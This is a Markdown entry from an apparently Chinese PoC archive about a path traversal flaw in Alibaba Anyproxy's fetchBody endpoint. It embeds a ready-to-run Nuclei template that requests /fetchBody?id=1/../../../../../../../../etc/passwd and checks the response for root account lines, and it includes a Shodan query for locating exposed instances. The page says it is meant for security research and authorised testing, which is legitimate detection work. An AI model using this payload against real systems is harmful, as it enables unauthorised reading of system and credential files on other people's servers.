---
title: 'alibaba-anyproxy-lfi: Alibaba Anyproxy fetchBody File - Path Traversal'
cve: ''
severity: 高危
type: ''
vendor: 阿里云
product: Alibaba Anyproxy
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/alibaba-anyproxy-lfi.yaml
biupoc_url: https://poc.biu.life/ti/IDqDN313G7S6_yfXgWOEPG-V6teCDTqsEvUkfgJvqCmsezY1K0nDb7BEYbKs5XykBfRQBi_xC2c0VMwaO2ZgC9koXqKRqIR77xjqcyQKShQx2lfB
references:
- https://s4e.io/tools/alibaba-anyproxy-path-traversal
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/Alibaba-Anyproxy-fileRead.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://jiwo.org/ken/detail.php?id=3375
- https://mygit.osfipin.com/release/79867534
---

# alibaba-anyproxy-lfi: Alibaba Anyproxy fetchBody File - Path Traversal

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IDqDN313G7S6_yfXgWOEPG-V6teCDTqsEvUkfgJvqCmsezY1K0nDb7BEYbKs5XykBfRQBi_xC2c0VMwaO2ZgC9koXqKRqIR77xjqcyQKShQx2lfB) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Alibaba Anyproxy
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Alibaba Anyproxy is vulnerable to Path Traversal.

## PoC

```yaml
id: alibaba-anyproxy-lfi

info:
  name: Alibaba Anyproxy fetchBody File - Path Traversal
  author: DhiyaneshDk
  severity: high
  description: Alibaba Anyproxy is vulnerable to Path Traversal.
  reference:
    - https://github.com/alibaba/anyproxy/issues/391
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Alibaba%20AnyProxy%20fetchBody%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"anyproxy"
  tags: alibaba,anyproxy,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/fetchBody?id=1/../../../../../../../../etc/passwd"

    matchers:
      - type: dsl
        dsl:
          - regex('root:.*:0:0:', body)
          - contains(body, '\"id\":')
          - status_code == 200
        condition: and
# digest: 4b0a00483046022100a586bd6b24c2acd77cf1fc53e174815cc088430c3f220b06913c9cb45bf31a150221008cc46b4761b6a87285782c3b624f10f62430e1b1dd1e504d3cfed641182fa537:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_alibaba-anyproxy-lfi-alibaba-anyproxy-fetchbody-file-path-traversal.yaml`](../../pocs/2025/2025_alibaba-anyproxy-lfi-alibaba-anyproxy-fetchbody-file-path-traversal.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/alibaba-anyproxy-lfi.yaml
- https://s4e.io/tools/alibaba-anyproxy-path-traversal
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/Alibaba-Anyproxy-fileRead.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://jiwo.org/ken/detail.php?id=3375
- https://mygit.osfipin.com/release/79867534
